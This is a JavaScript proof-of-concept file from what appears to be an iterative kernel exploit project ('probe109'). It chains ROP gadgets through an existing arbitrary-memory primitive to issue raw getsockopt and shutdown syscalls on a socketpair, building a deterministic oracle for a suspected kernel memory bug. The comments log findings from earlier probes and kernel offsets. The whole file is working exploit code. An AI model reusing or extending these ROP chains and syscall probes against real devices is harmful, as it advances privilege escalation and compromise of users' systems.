// probe109 — deterministic peer-write oracle via getsockopt(SO_ERROR).
//
// probe108: shutdown(S) succeeded, but accept(L) on a non-listening
// socketpair end returns EINVAL before the [+0x76] read. The socket-option
// path at 0x80715185 does read [+0x76], maps 0xa7 to 4, returns the value and
// zeroes it. So SO_ERROR (level SOL_SOCKET 0xffff, name 0x1007) is the oracle.
//
// Sequence: link S/L with cmd 0x24 (delay -1), baseline getsockopt(L),
// shutdown(S, SHUT_RDWR) -> getsockopt(L) must return 0xa5, repeat, then the
// reverse direction (shutdown(L) -> getsockopt(S)).
//
// Safe: no close, no free, no callback, no timer.
const P109_IFINDEX = -1;
const P109_SOL_SOCKET = 0xffff;
const P109_SO_ERROR = 0x1007;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const backing = native_context.stage.backing;
  const SOCKPAIR = b + 0x1cb00; // 135
  const NLC = b + 0x1d570; // 99
  const MOV_EDI = native_context.module + 0x25b5a51;

  const sv = malloc(16);
  for (let i = 0; i < 16; i++) write8(sv + i, 0);
  write32(sv + 8, 0xffffffff); // delay = -1

  const vals = [];
  for (let i = 0; i < 4; i++) {
    const v = malloc(4);
    const l = malloc(4);
    write32(v, 0);
    write32(l, 4);
    vals.push({ v, l });
  }

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;
  const raw = (qwords, tag) => {
    const self = nextSlot();
    calls.push({ raw: qwords.concat([t.pop_rdi, self, t.store_rax]), tag });
  };

  const getsockopt = (fdAddr, slot, tag) => {
    raw(
      [
        t.pop_rax, 118,
        t.pop_rdi, fdAddr,
        MOV_EDI,
        t.pop_rsi, P109_SOL_SOCKET,
        t.pop_rdx, P109_SO_ERROR,
        t.pop_rcx, slot.v,
        t.pop_r8, slot.l,
        t.pop_r9, 0,
        t.syscall_wrapper,
      ],
      tag,
    );
  };

  const shutdown = (fdAddr, tag) => {
    raw(
      [
        t.pop_rax, 134,
        t.pop_rdi, fdAddr,
        MOV_EDI,
        t.pop_rsi, 2, // SHUT_RDWR
        t.pop_rdx, 0,
        t.pop_rcx, 0,
        t.pop_r8, 0,
        t.pop_r9, 0,
        t.syscall_wrapper,
      ],
      tag,
    );
  };

  calls.push({ address: SOCKPAIR, args: [1, 1, 0, sv], tag: 'sp' });
  calls.push({ address: NLC, args: [P109_IFINDEX, 0x20000024, sv, 12], tag: 'link24' });

  getsockopt(sv + 4, vals[0], 'g0_base');
  shutdown(sv, 'sh1');
  getsockopt(sv + 4, vals[1], 'g1');
  shutdown(sv, 'sh2');
  getsockopt(sv + 4, vals[2], 'g2');
  shutdown(sv + 4, 'sh3');
  getsockopt(sv, vals[3], 'g3');

  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [
    { tag: 'sv', addr: sv, length: 16 },
    { tag: 'val0', addr: vals[0].v, length: 4 },
    { tag: 'val1', addr: vals[1].v, length: 4 },
    { tag: 'val2', addr: vals[2].v, length: 4 },
    { tag: 'val3', addr: vals[3].v, length: 4 },
  ];
  return calls;
}
